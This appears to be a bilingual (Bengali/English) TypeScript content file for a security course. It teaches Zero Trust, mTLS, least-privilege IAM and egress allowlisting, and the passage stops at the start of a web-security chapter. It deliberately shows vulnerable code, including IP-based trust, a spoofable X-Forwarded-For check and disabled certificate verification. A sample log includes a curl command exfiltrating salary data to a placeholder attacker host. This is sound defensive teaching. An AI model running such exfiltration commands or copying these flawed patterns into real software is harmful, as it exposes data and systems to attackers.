import type { DeepChapterContent } from "@/types/content";

export const SEC_DATA_DEEP_MAP: Record<string, DeepChapterContent> = {
  "zero-trust-iam-firewall": {
    primer: {
      title: {
        bn: "Zero Trust, IAM ও Micro-Segmentation-এর ৫টি মূল ধারণা",
        en: "5 Core Concepts Behind Zero Trust, IAM & Micro-Segmentation",
      },
      intro: {
        bn: "পুরোনো অফিস ফায়ারওয়াল বা VPN কেবল বাইরের দরজা পাহারা দিত—ভেতরে ঢুকে পড়লেই সব সার্ভার উন্মুক্ত থাকত। নিচের ৫টি ধারণা বুঝলে আধুনিক ক্লাউড ও মাইক্রোসার্ভিস নিরাপত্তা পুরোপুরি স্পষ্ট হয়ে যাবে।",
        en: "Legacy VPNs guarded only the outer castle gate—once inside, attackers roamed freely. Master these five concepts to design breach-resilient cloud systems.",
      },
      terms: [
        {
          term: "Lateral Movement",
          meaning: {
            bn: "একটি দুর্বল সার্ভার বা কন্টেইনার দখলের পর আক্রমণকারী ইন্টারনাল নেটওয়ার্ক বেয়ে ডাটাবেস, কেভল্ট বা অ্যাডমিন নোডে ছড়িয়ে পড়া।",
            en: "An attacker pivoting east-west across internal hosts after compromising a single edge container or workstation.",
          },
        },
        {
          term: "NIST SP 800-207 (Zero Trust)",
          meaning: {
            bn: "'Never Trust, Always Verify'—কোনো IP বা সাবনেটে থাকা মানেই নিরাপদ নয়; প্রতিটি রিকোয়েস্টে আইডেন্টিটি ও অনুমতি যাচাই বাধ্যতামূলক।",
            en: "'Never Trust, Always Verify'—network location grants zero implicit trust; every request must authenticate and authorize explicitly.",
          },
        },
        {
          term: "OIDC / SPIFFE Workload ID",
          meaning: {
            bn: "স্থায়ী পাসওয়ার্ড বা স্ট্যাটিক API key-এর বদলে স্বল্পমেয়াদি (১৫–৬০ মিনিট) ক্রিপ্টোগ্রাফিক আইডেন্টিটি (JWT বা X.509 SVID)।",
            en: "Short-lived cryptographic workload identities (OIDC JWTs or SPIFFE X.509 SVIDs) that rotate automatically instead of static secrets.",
          },
        },
        {
          term: "mTLS (Mutual TLS)",
          meaning: {
            bn: "সাধারণ HTTPS-এ শুধু সার্ভার সার্টিফিকেট দেখায়; mTLS-এ ক্লায়েন্ট ও সার্ভার *দুজনেই* পরস্পরের X.509 সার্টিফিকেট যাচাই করে।",
            en: "Two-way TLS where both the calling service and receiving service verify each other's X.509 certificates on every connection.",
          },
        },
        {
          term: "Micro-Segmentation & Egress Firewall",
          meaning: {
            bn: "সার্ভিসগুলোর মাঝখানে Default-Deny দেয়াল তোলা এবং আউটবাউন্ড ট্রাফিক শুধু অনুমোদিত ডোমেইন/পোর্টে সীমাবদ্ধ রাখা।",
            en: "Isolating workloads with default-deny east-west rules plus strict outbound allowlists that stop data exfiltration and C2 callbacks.",
          },
        },
      ],
    },

    naiveExample: {
      heading: {
        bn: "ক্যাসল-অ্যান্ড-মোট ভুল: 'অফিস VPN বা 10.0.0.0/8 থেকে এলেই ট্রাস্টেড!'",
        en: "Castle-and-Moat Fallacy: 'If It Comes From 10.0.0.0/8, Trust It!'",
      },
      intro: {
        bn: "পুরোনো ডিজাইনে ইন্টারনাল API শুধু সোর্স IP দেখে অনুমতি দিত। দেখো, একটি কম গুরুত্বপূর্ণ মার্কেটিং সার্ভিস কম্প্রোমাইজ হলে কীভাবে পুরো পেরোল ডাটাবেস চুরি হয়!",
        en: "Legacy internal APIs often trust any caller inside the private VPC or VPN subnet. Watch how a single breached marketing pod drains the payroll service.",
      },
      lang: "csharp",
      code: `// VULNERABLE: Perimeter-only trust (Castle-and-Moat)
app.MapGet("/internal/payroll/export", (HttpContext ctx, PayrollRepo repo) =>
{
    var remoteIp = ctx.Connection.RemoteIpAddress?.ToString() ?? "";
    // Assumes every host inside the corporate VPC/VPN is friendly!
    if (remoteIp.StartsWith("10."))
    {
        return Results.Ok(repo.DumpAllSalaries());
    }
    return Results.Forbid();
});`,
      output: `[BREACH] Marketing pod (10.0.4.22) compromised via image parser RCE.
[PIVOT]  GET http://payroll-svc/internal/payroll/export -> 200 OK (18,400 rows)
[EXFIL]  curl -X POST https://drop.attacker.invalid -d @salaries.json -> 200 OK`,
      whyItFailed: [
        {
          bn: "নেটওয়ার্ক লোকেশন (`10.x.x.x`) প্রমাণ করে না কোন সার্ভিস কল করছে বা তার পেরোল দেখার অনুমতি আছে কি না।",
          en: "An internal IP address proves only network placement, never workload identity or least-privilege authorization.",
        },
        {
          bn: "কোনো Micro-Segmentation না থাকায় মার্কেটিং পড সরাসরি পেরোল সার্ভিসে পৌঁছাতে পেরেছে।",
          en: "Without micro-segmentation, a low-privilege marketing pod had direct Layer-4 reachability to the payroll service.",
        },
        {
          bn: "Egress Firewall না থাকায় চুরি করা ডেটা অবাধে ইন্টারনেটের অজানা সার্ভারে বের হয়ে গেছে।",
          en: "Missing egress firewall rules allowed the breached pod to exfiltrate stolen data straight to an external server.",
        },
      ],
    },

    microSteps: [
      {
        stepTitle: {
          bn: "ধাপ ১: IP বিশ্বাসের বদলে স্বল্পমেয়াদি OIDC/JWT যাচাই",
          en: "Step 1: Replace IP Trust With Short-Lived OIDC/JWT Verification",
        },
        explain: {
          bn: "প্রতিটি রিকোয়েস্টে ক্রিপ্টোগ্রাফিক স্বাক্ষর, ইস্যুয়ার, অডিয়েন্স ও স্বল্প মেয়াদ (`exp`) যাচাই করো—লং-লিভড API কী নয়।",
          en: "Verify a signed, short-lived OIDC token's issuer, audience, signature, and expiration on every hop instead of checking source IPs.",
        },
        lang: "csharp",
        code: `builder.Services.AddAuthentication("Bearer")
    .AddJwtBearer(options =>
    {
        options.Authority = "https://idp.corp.example";
        options.Audience = "payroll-api";
        options.TokenValidationParameters = new TokenValidationParameters
        {
            ValidateIssuer = true,
            ValidateAudience = true,
            ValidateLifetime = true,
            ClockSkew = TimeSpan.FromSeconds(30) // tight expiry window
        };
    });`,
        output: `401 Unauthorized -> Missing or expired Bearer token from 10.0.4.22`,
        breakdown: [
          {
            bn: "স্বল্পমেয়াদি টোকেন (যেমন ৫–১৫ মিনিট) চুরি হলেও আক্রমণকারীর হাতে ব্যবহারের সময় খুবই কম থাকে।",
            en: "Short token TTLs drastically shrink the replay window even if a token leaks from memory.",
          },
        ],
      },
      {
        stepTitle: {
          bn: "ধাপ ২: সার্ভিস-টু-সার্ভিস mTLS ও SPIFFE আইডেন্টিটি যাচাই",
          en: "Step 2: Enforce Service-to-Service mTLS With SPIFFE SAN Checks",
        },
        explain: {
          bn: "শুধু সার্ভার নয়, কল করা সার্ভিসের X.509 ক্লায়েন্ট সার্টিফিকেট ও তার `spiffe://` URI যাচাই করলে ভুয়া পড ছদ্মবেশ ধরতে পারে না।",
          en: "Require mutual TLS and inspect the client certificate's SPIFFE URI SAN so only cryptographically attested workloads can connect.",
        },
        lang: "csharp",
        code: `const string AllowedSpiffeId = "spiffe://prod.corp/ns/finance/sa/payroll-worker";

bool IsTrustedPeer(X509Certificate2? clientCert)
{
    if (clientCert is null || !clientCert.Verify()) return false;
    var sanText = clientCert.Extensions["2.5.29.17"]?.Format(false) ?? "";
    return sanText.Contains(AllowedSpiffeId, StringComparison.Ordinal);
}`,
        output: `TLS Handshake Rejected -> Peer spiffe://prod.corp/ns/web/sa/marketing not allowed`,
        breakdown: [
          {
            bn: "SPIRE/Service Mesh স্বয়ংক্রিয়ভাবে প্রতি ১৫ মিনিটে X.509 SVID রোটেট করে—কোনো ম্যানুয়াল সিক্রেট শেয়ারিং লাগে না।",
            en: "SPIFFE/SPIRE automatically rotates X.509 SVIDs every few minutes, eliminating static shared secrets.",
          },
        ],
      },
      {
        stepTitle: {
          bn: "ধাপ ৩: Least-Privilege IAM ও Default-Deny পলিসি",
          en: "Step 3: Default-Deny Least-Privilege IAM Evaluation",
        },
        explain: {
          bn: "যেকোনো সার্ভিসকে কেবল তার কাজের জন্য ন্যূনতম `scope` ও নির্দিষ্ট রিসোর্স অ্যাক্সেস দাও; বাকি সবকিছু ডিফল্টভাবে Deny।",
          en: "Grant each workload the exact action-resource pair it needs and implicitly deny every unlisted combination.",
        },
        lang: "rust",
        code: `#[derive(PartialEq, Eq)]
enum Workload { MarketingPod, PayrollWorker, AuditReader }

#[derive(PartialEq, Eq)]
enum Action { ReadPayrollSummary, ExportPayroll, ReadAuditLog }

fn evaluate_iam(caller: Workload, action: Action) -> bool {
    matches!(
        (caller, action),
        (Workload::PayrollWorker, Action::ReadPayrollSummary)
            | (Workload::PayrollWorker, Action::ExportPayroll)
            | (Workload::AuditReader, Action::ReadAuditLog)
    ) // Implicit Default-Deny for everything else!
}`,
        output: `evaluate_iam(MarketingPod, ExportPayroll) => false (403 Forbidden)`,
        breakdown: [
          {
            bn: "Rust-এর `matches!` প্যাটার্নে নতুন কোনো `Action` যোগ হলে স্পষ্টভাবে অনুমোদন না দেওয়া পর্যন্ত তা স্বয়ংক্রিয়ভাবে ব্লক থাকে।",
            en: "Because only explicit tuples return `true`, adding new sensitive actions defaults safely to deny.",
          },
        ],
      },
      {
        stepTitle: {
          bn: "ধাপ ৪: Micro-Segmentation ও Egress Firewall Allowlist",
          en: "Step 4: Micro-Segmentation & Strict Egress Allowlisting",
        },
        explain: {
          bn: "ভেতরের পড যেন কেবল অনুমোদিত সার্ভিস ও নির্দিষ্ট আউটবাউন্ড পোর্টেই কথা বলতে পারে—এভাবে Lateral Movement ও Data Exfiltration দুটোই বন্ধ হয়।",
          en: "Lock down both ingress and egress traffic per workload so even a compromised container cannot reach unauthorized databases or external drop servers.",
        },
        lang: "csharp",
        code: `// Application + Network Egress Allowlist Policy
static readonly HashSet<string> AllowedEgressHosts = new(StringComparer.OrdinalIgnoreCase)
{
    "payments.stripe.com",
    "kms.internal.corp"
};

bool CanConnectOutbound(Uri target)
    => target.Scheme == Uri.UriSchemeHttps
       && target.Port == 443
       && AllowedEgressHosts.Contains(target.Host);`,
        output: `EGRESS BLOCKED -> https://drop.attacker.invalid:443 dropped by default-deny firewall`,
        breakdown: [
          {
            bn: "Kubernetes NetworkPolicy বা Cloud Security Group-এ `egress` ব্লক করলে রিভার্স শেল ও ডেটা পাচার দুটোই থেমে যায়।",
            en: "Pairing Kubernetes `NetworkPolicy` egress rules with an egress proxy stops reverse shells and silent data exfiltration.",
          },
        ],
      },
    ],

    symbolWarning: {
      title: {
        bn: "Zero Trust ও ফায়ারওয়ালের ৪টি গুরুত্বপূর্ণ সিম্বল",
        en: "4 Critical Zero Trust & Firewall Symbols to Recognize",
      },
      items: [
        {
          symbol: "0.0.0.0/0",
          context: { bn: "সিকিউরিটি গ্রুপ / ফায়ারওয়াল রুল", en: "Firewall / CIDR Rule" },
          meaning: {
            bn: "সমগ্র ইন্টারনেট বোঝায়—ডাটাবেস বা ইন্টারনাল এন্ডপয়েন্টের Ingress বা অবাধ Egress-এ এটি ভয়ংকর ঝুঁকি!",
            en: "Matches the entire IPv4 internet—never expose internal ports or unrestricted egress to `0.0.0.0/0`.",
          },
        },
        {
          symbol: "spiffe://",
          context: { bn: "X.509 SAN ওয়ার্কলোড আইডেন্টিটি", en: "Workload Identity URI" },
          meaning: {
            bn: "IP-নিরপেক্ষ ক্লাউড ওয়ার্কলোড পরিচয় (`spiffe://trust-domain/ns/name`), যা কন্টেইনার রিস্টার্ট হলেও নির্ভরযোগ্য থাকে।",
            en: "IP-independent cryptographic workload identifier (`spiffe://domain/path`) embedded in short-lived SVIDs.",
          },
        },
        {
          symbol: "mTLS",
          context: { bn: "ইস্ট-ওয়েস্ট সার্ভিস ট্রাফিক", en: "Mutual TLS Handshake" },
          meaning: {
            bn: "সার্ভার ও ক্লায়েন্ট উভয় দিকের সার্টিফিকেট যাচাই—ইন্টারনাল নেটওয়ার্কে মিটম (MITM) ও ছদ্মবেশী কলার আটকায়।",
            en: "Mutual authentication and encryption between microservices, blocking spoofing and internal eavesdropping.",
          },
        },
        {
          symbol: "Default Deny",
          context: { bn: "IAM ও NetworkPolicy মূলনীতি", en: "Policy Baseline" },
          meaning: {
            bn: "কোনো Allow নিয়ম না মিললে স্বয়ংক্রিয়ভাবে ব্লক—সিকিউরিটির সবচেয়ে মৌলিক ভিত্তি।",
            en: "Block all traffic and permissions unless an explicit, narrowly scoped allow rule matches.",
          },
        },
      ],
    },

    expressionInspector: [
      {
        expr: "spiffe://prod/ns/pay/sa/api",
        type: "SPIFFE SVID URI",
        value: "Short-lived X.509 SAN",
        explanation: {
          bn: "কন্টেইনারের পরিবর্তনশীল IP-এর বদলে ক্রিপ্টোগ্রাফিকভাবে প্রমাণিত সার্ভিস আইডেন্টিটি।",
          en: "Cryptographically verified service identity that survives dynamic container IP changes.",
        },
      },
      {
        expr: "ClientCertificateMode.RequireCertificate",
        type: "Kestrel mTLS Option",
        value: "Enforces Peer Cert",
        explanation: {
          bn: "বৈধ ক্লায়েন্ট সার্টিফিকেট ছাড়া কোনো ইন্টারনাল কানেকশন গ্রহণই করবে না।",
          en: "Rejects any internal connection that fails to present a valid client X.509 certificate.",
        },
      },
      {
        expr: "ClockSkew = TimeSpan.FromSeconds(30)",
        type: "JWT Validation",
        value: "Tight Expiry Window",
        explanation: {
          bn: "ডিফল্ট ৫ মিনিট grace period কমিয়ে ৩০ সেকেন্ড করলে মেয়াদোত্তীর্ণ টোকেন দ্রুত অকার্যকর হয়।",
          en: "Shrinks the default 5-minute tolerance so expired tokens are rejected promptly.",
        },
      },
      {
        expr: "egress: [db:5432, kms:443]",
        type: "Micro-Segmentation",
        value: "Blocks C2 & Exfil",
        explanation: {
          bn: "ওয়ার্কলোড শুধু অনুমোদিত ডাটাবেস ও KMS পোর্টেই বাইরে যেতে পারবে—অজানা ডোমেইনে নয়।",
          en: "Restricts outbound sockets strictly to required dependencies, stopping data exfiltration.",
        },
      },
    ],

    traps: [
      {
        title: {
          bn: "Trap 1: ক্লায়েন্টের পাঠানো `X-Forwarded-For` বা সোর্স IP বিশ্বাস করা",
          en: "Trap 1: Trusting `X-Forwarded-For` or Private IP Subnets for Auth",
        },
        severity: "security",
        lang: "csharp",
        incorrectCode: `// Spoofable header! Attacker sends: X-Forwarded-For: 127.0.0.1
var ip = ctx.Request.Headers["X-Forwarded-For"].ToString();
if (ip == "127.0.0.1" || ip.StartsWith("10."))
    return Results.Ok(adminSecrets);`,
        errorOutput: `AUTH BYPASS: External attacker spoofed X-Forwarded-For: 127.0.0.1 -> 200 OK`,
        correctCode: `// Require cryptographically signed JWT + explicit authorization policy
app.MapGet("/admin/secrets", [Authorize(Policy = "SecretsAdmin")] (ClaimsPrincipal user) =>
{
    return Results.Ok(GetScopedSecrets(user));
});`,
        explanation: {
          bn: "HTTP হেডার সহজেই জাল করা যায় এবং প্রাইভেট IP কেবল নেটওয়ার্ক অবস্থান দেখায়। সবসময় স্বাক্ষরিত টোকেন বা mTLS সার্টিফিকেট যাচাই করো।",
          en: "HTTP headers can be forged trivially and private IPs do not prove caller identity. Enforce signed OIDC/mTLS policies instead.",
        },
      },
      {
        title: {
          bn: "Trap 2: IAM পলিসিতে ওয়াইল্ডকার্ড (`*`) বা ব্ল্যাকলিস্ট ব্যবহার করা",
          en: "Trap 2: Using Wildcard (`*`) Grants or Fragile Deny-Lists in IAM",
        },
        severity: "security",
        lang: "rust",
        incorrectCode: `// Fragile deny-list: forgets new endpoints like "kms:Decrypt"!
fn is_allowed(action: &str) -> bool {
    action != "db:DropTable" && action != "iam:DeleteUser"
}`,
        errorOutput: `PRIVILEGE ESCALATION: Compromised worker invoked "kms:Decrypt" -> ALLOWED!`,
        correctCode: `// Strict allowlist: anything not listed is automatically denied
const ALLOWED: &[&str] = &["orders:Read", "orders:Create"];
fn is_allowed(action: &str) -> bool {
    ALLOWED.contains(&action)
}`,
        explanation: {
          bn: "ব্ল্যাকলিস্ট সবসময় নতুন ফিচার বা অজানা অ্যাকশন মিস করে। Least-Privilege মানে শুধু প্রয়োজনীয় অ্যাকশনের স্পষ্ট Allowlist।",
          en: "Deny-lists break the moment a new privileged API is added. Always enforce an explicit least-privilege allowlist.",
        },
      },
      {
        title: {
          bn: "Trap 3: ইন্টারনাল mTLS ক্লায়েন্টে সার্টিফিকেট যাচাই বন্ধ রাখা (`SSL_VERIFY_NONE`)",
          en: "Trap 3: Disabling Peer Certificate Verification (`SSL_VERIFY_NONE`) Internally",
        },
        severity: "security",
        lang: "c",
        incorrectCode: `// DANGEROUS: Accepts any self-signed attacker certificate!
SSL_CTX_set_verify(ctx, SSL_VERIFY_NONE, NULL);`,
        errorOutput: `MITM SUCCEEDED: Rogue container presented self-signed cert and hijacked traffic!`,
        correctCode: `// Enforce strict CA chain & hostname/SAN verification
SSL_CTX_set_verify(ctx, SSL_VERIFY_PEER | SSL_VERIFY_FAIL_IF_NO_PEER_CERT, NULL);
SSL_CTX_load_verify_locations(ctx, "/etc/spire/trust-bundle.pem", NULL);`,
        explanation: {
          bn: "সার্টিফিকেট যাচাই ছাড়া TLS শুধু এনক্রিপ্ট করে কিন্তু পরিচয় প্রমাণ করে না—যেকোনো rogue পড MITM করে ডেটা পড়তে পারে।",
          en: "TLS without peer verification encrypts traffic to the attacker. Always enforce CA verification and SAN checks on internal mTLS links.",
        },
      },
    ],

    advancedDive: {
      heading: {
        bn: "NIST SP 800-207 আর্কিটেকচার: PEP/PDP, SPIFFE রোটেট ও Egress Proxy",
        en: "NIST SP 800-207 in Production: PEP/PDP, SPIFFE Rotation & Egress Proxies",
      },
      intro: {
        bn: "বড় ক্লাউড অর্গানাইজেশনে Zero Trust কোনো একটি প্রোডাক্ট নয়—এটি Policy Decision Point (PDP), Policy Enforcement Point (PEP), এবং স্বয়ংক্রিয় আইডেন্টিটি রোটেশনের সমন্বয়।",
        en: "Production Zero Trust separates policy decisions from enforcement points while continuously rotating workload identities.",
      },
      blocks: [
        {
          title: {
            bn: "১. Policy Enforcement Point (PEP) বনাম Policy Engine (PDP)",
            en: "1. Decoupling Enforcement (PEP) From Policy Decisions (PDP)",
          },
          body: {
            bn: "API Gateway বা Envoy sidecar হলো **PEP**, যা প্রতিটি রিকোয়েস্ট আটকে **OPA (Open Policy Agent)** বা সেন্ট্রাল **PDP**-কে জিজ্ঞেস করে: এই SPIFFE আইডি, এই JWT স্কোপ, এবং এই ডিভাইস স্টেট কি রিসোর্সটি পড়তে পারবে?",
            en: "An Envoy sidecar or API gateway acts as the **PEP**, querying a central **PDP** (like OPA) with caller identity, token scopes, and resource attributes before forwarding traffic.",
          },
          lang: "csharp",
          code: `// Zero-Trust Policy Decision Request (PEP -> PDP)
public record AuthzQuery(
    string SpiffeId,
    string TenantId,
    string HttpMethod,
    string ResourcePath,
    string[] Scopes);`,
        },
        {
          title: {
            bn: "২. L7 Egress Proxy ও DNS-ভিত্তিক Exfiltration প্রতিরোধ",
            en: "2. L7 Egress Proxy & Blocking DNS Tunneling",
          },
          body: {
            bn: "শুধু IP-ভিত্তিক ফায়ারওয়াল নয়—সব আউটবাউন্ড HTTP/HTTPS ট্রাফিক একটি সেন্ট্রাল Egress Proxy (যেমন Envoy/Squid)-এর ভেতর দিয়ে পাঠাও যেখানে ডোমেইন allowlist, TLS SNI ম্যাচিং এবং অডিট লগিং চালু থাকে।",
            en: "Route all outbound workload traffic through an inspecting L7 egress proxy enforcing SNI/Host allowlists and logging every external connection to SIEM.",
          },
        },
      ],
      checklist: [
        {
          bn: "কোনো ইন্টারনাল API-তে প্রাইভেট IP বা VPN সাবনেট দেখে স্বয়ংক্রিয় ট্রাস্ট দেওয়া যাবে না।",
          en: "Never grant implicit trust based on VPN membership or RFC1918 private IP ranges.",
        },
        {
          bn: "সার্ভিস-টু-সার্ভিস যোগাযোগে mTLS এবং স্বল্পমেয়াদি OIDC/SPIFFE আইডেন্টিটি চালু রাখো।",
          en: "Enforce mTLS and short-lived OIDC/SPIFFE credentials for all east-west service calls.",
        },
        {
          bn: "প্রতিটি ওয়ার্কলোডে Default-Deny Micro-Segmentation ও Least-Privilege IAM রোল বসাও।",
          en: "Apply default-deny micro-segmentation and narrow least-privilege IAM roles per workload.",
        },
        {
          bn: "আউটবাউন্ড ট্রাফিকের জন্য Egress Allowlist চালু রাখো যাতে কম্প্রোমাইজ হলেও ডেটা পাচার না হয়।",
          en: "Restrict outbound connectivity with strict egress allowlists to block exfiltration and C2.",
        },
      ],
    },

    practicePrompt: {
      title: {
        bn: "মিনি চ্যালেঞ্জ: Zero-Trust সার্ভিস গার্ড লেখো",
        en: "Mini Challenge: Write a Zero-Trust Service-to-Service Guard",
      },
      prompt: {
        bn: "একটি `ValidateServiceCall` মেথড লেখো যা (১) অনুমোদিত SPIFFE ID যাচাই করবে, (২) JWT টোকেন মেয়াদোত্তীর্ণ কি না দেখবে, এবং (৩) প্রয়োজনীয় `scope` না থাকলে `false` (Default Deny) ফেরাবে।",
        en: "Write a `ValidateServiceCall` guard that checks an allowlisted SPIFFE ID, verifies token expiration against UTC time, and requires an explicit scope (default deny).",
      },
      hint: {
        bn: "তিনটি শর্তই `true` হলে কেবল অনুমতি দেবে: `AllowedPeers.Contains(spiffeId)`, `expiresUtc > nowUtc`, এবং `scopes.Contains(requiredScope)`।",
        en: "Require all three checks to pass: allowlisted SPIFFE ID, unexpired token (`expiresUtc > nowUtc`), and explicit required scope.",
      },
      lang: "csharp",
      sampleSolution: `static readonly HashSet<string> AllowedPeers = new(StringComparer.Ordinal)
{
    "spiffe://prod.corp/ns/billing/sa/invoice-api"
};

bool ValidateServiceCall(
    string? spiffeId,
    DateTime expiresUtc,
    DateTime nowUtc,
    string[] scopes,
    string requiredScope)
{
    if (string.IsNullOrEmpty(spiffeId) || !AllowedPeers.Contains(spiffeId))
        return false; // unknown workload identity
    if (expiresUtc <= nowUtc)
        return false; // expired short-lived credential
    return scopes.Contains(requiredScope, StringComparer.Ordinal);
}`,
    },

    nextBridge: {
      text: {
        bn: "নেটওয়ার্ক ও সার্ভিস বাউন্ডারি এখন Zero Trust দিয়ে সুরক্ষিত। **কিন্তু অ্যাপ্লিকেশন লেয়ারে SQL Injection, BOLA/IDOR আর SSRF দিয়ে অ্যাটাকাররা কীভাবে বৈধ ট্রাফিকের ভেতরেই হামলা চালায়?** চলো দেখি Web & API Security চ্যাপ্টারে!",
        en: "Your network and service boundaries now follow Zero Trust. **Next: how do attackers exploit the application layer itself via SQLi, BOLA/IDOR, and SSRF?** Let's dive into Web & API Security.",
      },
      nextSlug: "web-api-security-owasp",
      nextTitle: {
        bn: "ওয়েব ও API সিকিউরিটি: SQLi, IDOR ও SSRF",
        en: "Web & API Security: SQLi, IDOR & SSRF",
      },
    },

    extraTradeoffs: [
      {
        label: { bn: "mTLS ও আইডেন্টিটি টুলিং", en: "mTLS & Identity Tooling" },
        c: { bn: "OpenSSL/BoringSSL-এ ম্যানুয়াল cert/SAN যাচাই", en: "Manual OpenSSL/BoringSSL cert & SAN checks" },
        rust: { bn: "`rustls` মেমোরি-সেফ TLS + টাইপ-সেফ পলিসি", en: "Memory-safe `rustls` + typed policy checks" },
        csharp: { bn: "বিল্ট-ইন Kestrel mTLS ও ASP.NET OIDC মিডলওয়্যার", en: "Built-in Kestrel mTLS + OIDC policy middleware" },
      },
      {
        label: { bn: "IAM পলিসি নিরাপত্তা", en: "IAM Policy Safety" },
        c: { bn: "স্ট্রিং তুলনায় ভুলের ঝুঁকি বেশি", en: "Error-prone manual string checks" },
        rust: { bn: "Exhaustive `match` নতুন অ্যাকশন মিস হতে দেয় না", en: "Exhaustive `match` prevents missed actions" },
        csharp: { bn: "ডিক্লারেটিভ `[Authorize(Policy=...)]` অ্যাট্রিবিউট", en: "Declarative `[Authorize(Policy=...)]` policies" },
      },
      {
        label: { bn: "Egress ও হ্যান্ডশেক খরচ", en: "Egress & Handshake Cost" },
        c: { bn: "ন্যূনতম CPU ওভারহেড (sidecar/proxy-র জন্য সেরা)", en: "Lowest CPU overhead (ideal for proxies)" },
        rust: { bn: "কম মেমোরি ও নিরাপদ হাই-থ্রুপুট নেটওয়ার্ক প্রক্সি", en: "Low-memory, safe high-throughput proxies" },
        csharp: { bn: "TLS session resumption + `IHttpClientFactory` পুলিং", en: "Fast with TLS resumption & `IHttpClientFactory`" },
      },
    ],

    extraQuiz: [
      {
        id: "zt-q2",
        question: {
          bn: "কেন ঐতিহ্যবাহী 'Castle-and-Moat' VPN আর্কিটেকচার Lateral Movement ঠেকাতে ব্যর্থ হয়?",
          en: "Why does a traditional castle-and-moat VPN architecture fail to contain lateral movement?",
        },
        options: [
          { bn: "VPN কখনো এনক্রিপশন ব্যবহার করে না", en: "VPNs never encrypt network packets" },
          { bn: "একবার পেরিমিটারের ভেতরে ঢুকে পড়লে ইন্টারনাল হোস্টগুলো একে অপরকে অন্ধভাবে বিশ্বাস করে", en: "Once inside the perimeter, internal workloads implicitly trust each other based on private IPs" },
          { bn: "VPN কেবল HTTP/1.0 সাপোর্ট করে", en: "VPNs only support HTTP/1.0 traffic" },
        ],
        correctIndex: 1,
        explanation: {
          bn: "ফ্ল্যাট প্রাইভেট নেটওয়ার্কে একটি হোস্ট কম্প্রোমাইজ হলেই অ্যাটাকার কোনো বাধা ছাড়াই অন্যান্য ডাটাবেস ও সার্ভিসে ছড়িয়ে পড়তে পারে।",
          en: "Implicit trust inside a flat private subnet lets attackers pivot freely from one breached node to critical databases.",
        },
      },
      {
        id: "zt-q3",
        question: {
          bn: "মাইক্রোসার্ভিসে স্ট্যাটিক API key-এর বদলে SPIFFE SVID বা স্বল্পমেয়াদি OIDC টোকেন কেন বেশি নিরাপদ?",
          en: "Why are short-lived SPIFFE SVIDs or OIDC tokens safer than static long-lived API keys for service-to-service auth?",
        },
        options: [
          { bn: "স্বয়ংক্রিয়ভাবে রোটেট হয় এবং চুরি হলেও কয়েক মিনিটে মেয়াদ শেষ হয়ে ব্লাস্ট-রেডিয়াস ছোট রাখে", en: "They rotate automatically and expire within minutes, drastically shrinking the blast radius if leaked" },
          { bn: "এগুলোর জন্য TLS লাগে না", en: "They eliminate the need for TLS encryption" },
          { bn: "এগুলো শুধু `127.0.0.1`-এ কাজ করে", en: "They only work on `127.0.0.1`" },
        ],
        correctIndex: 0,
        explanation: {
          bn: "স্ট্যাটিক কী ফাঁস হলে মাসের পর মাস অপব্যবহার হতে পারে; স্বল্পমেয়াদি ক্রিপ্টোগ্রাফিক আইডেন্টিটি স্বয়ংক্রিয়ভাবে রিনিউ ও বাতিল হয়।",
          en: "Static secrets stay valid until manually rotated, whereas short-lived SPIFFE/OIDC credentials expire automatically.",
        },
      },
      {
        id: "zt-q4",
        question: {
          bn: "সাধারণ HTTPS (one-way TLS) এবং mTLS (Mutual TLS)-এর মধ্যে মূল পার্থক্য কী?",
          en: "What is the key difference between standard one-way TLS and Mutual TLS (mTLS)?",
        },
        options: [
          { bn: "mTLS কেবল UDP পোর্টে চলে", en: "mTLS runs exclusively over UDP" },
          { bn: "mTLS-এ সার্ভার ও ক্লায়েন্ট উভয়ই পরস্পরের X.509 সার্টিফিকেট যাচাই করে", en: "In mTLS, both the server AND the client present and verify X.509 certificates" },
          { bn: "mTLS এনক্রিপশন বন্ধ করে গতি বাড়ায়", en: "mTLS disables encryption to reduce latency" },
        ],
        correctIndex: 1,
        explanation: {
          bn: "mTLS উভয় প্রান্তের ক্রিপ্টোগ্রাফিক পরিচয় নিশ্চিত করে, ফলে অননুমোদিত সার্ভিস ইন্টারনাল এন্ডপয়েন্টে যুক্ত হতে পারে না।",
          en: "Mutual authentication verifies both peers cryptographically, preventing unauthorized internal callers from connecting.",
        },
      },
      {
        id: "zt-q5",
        question: {
          bn: "একটি কম্প্রোমাইজড কন্টেইনার যাতে চুরি করা ডেটা অ্যাটাকারের সার্ভারে পাঠাতে না পারে, তার জন্য কোন নিয়ন্ত্রণটি সরাসরি কাজ করে?",
          en: "Which control directly stops a compromised container from exfiltrating stolen data to an attacker's external server?",
        },
        options: [
          { bn: "Default-Deny Egress Firewall ও আউটবাউন্ড ডোমেইন Allowlist", en: "A default-deny egress firewall with a strict outbound domain/port allowlist" },
          { bn: "সার্ভারের RAM দ্বিগুণ করা", en: "Doubling container RAM allocation" },
          { bn: "CORS হেডারে `*` বসানো", en: "Setting `Access-Control-Allow-Origin: *`" },
        ],
        correctIndex: 0,
        explanation: {
          bn: "Egress Allowlist অনুমোদিত বাইরের ডোমেইন ছাড়া বাকি সব আউটবাউন্ড কানেকশন ড্রপ করে দেয়, ফলে ডেটা পাচার ও রিভার্স শেল ব্যর্থ হয়।",
          en: "Default-deny egress rules drop unauthorized outbound connections, cutting off both exfiltration and C2 channels.",
        },
      },
    ],
  },

  "web-api-security-owasp": {
    primer: {
      title: {
        bn: "Web ও API সিকিউরিটির ৫টি মূল প্রতিরক্ষা স্তম্ভ",
        en: "5 Pillars of Web & API Security (OWASP Top 10 / API Top 10)",
      },
      intro: {
        bn: "বাস্তব প্রোডাকশন ব্রেকের ৮০% ঘটে কয়েকটি পরিচিত ভুল থেকে—SQLi, BOLA/IDOR, SSRF, XSS/CSRF এবং দুর্বল পাসওয়ার্ড হ্যাশিং। এই ৫টি ধারণা আয়ত্ত করলে তুমি বেশিরভাগ অ্যাপ-সেক ঝুঁকি প্রথম দেখাতেই ধরতে পারবে।",
        en: "Most real-world breaches stem from a handful of classic bugs: SQLi, BOLA/IDOR, SSRF, XSS/CSRF, and weak password hashing. Learn these five pillars first.",
      },
      terms: [
        {
          term: "Parameterized Query",
          meaning: {
            bn: "SQL কমান্ড স্ট্রাকচার আর ইউজার ডেটা আলাদা বাইন্ড করা—ফলে `' OR 1=1 --` কখনোই কোড হিসেবে রান হতে পারে না।",
            en: "Separating SQL syntax from bound parameter values so untrusted input can never alter the query's parse tree.",
          },
        },
        {
          term: "BOLA / IDOR & Postgres RLS",
          meaning: {
